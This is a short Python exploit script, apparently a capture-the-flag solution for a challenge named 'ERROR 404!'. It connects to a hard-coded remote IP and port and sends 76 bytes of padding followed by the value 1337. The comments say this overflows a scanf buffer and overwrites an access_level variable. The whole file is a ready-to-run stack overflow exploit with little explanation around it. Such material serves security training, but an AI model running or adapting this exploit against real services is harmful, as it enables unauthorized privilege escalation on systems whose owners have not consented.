#!/usr/bin/env python3
# ERROR 404! - scanf("%s") into buffer at rbp-0x50, access_level at rbp-0x04.
# 76 bytes of padding then overwrite access_level with 0x539 (1337).
import socket, struct

s = socket.create_connection(("34.100.195.217", 5001))
s.recv(4096)                       # "Enter your username: "

payload  = b"A" * 76
payload += struct.pack("<I", 0x539)   # access_level == 1337
payload += b"\n"

s.sendall(payload)
print(s.recv(4096).decode(errors="replace"))
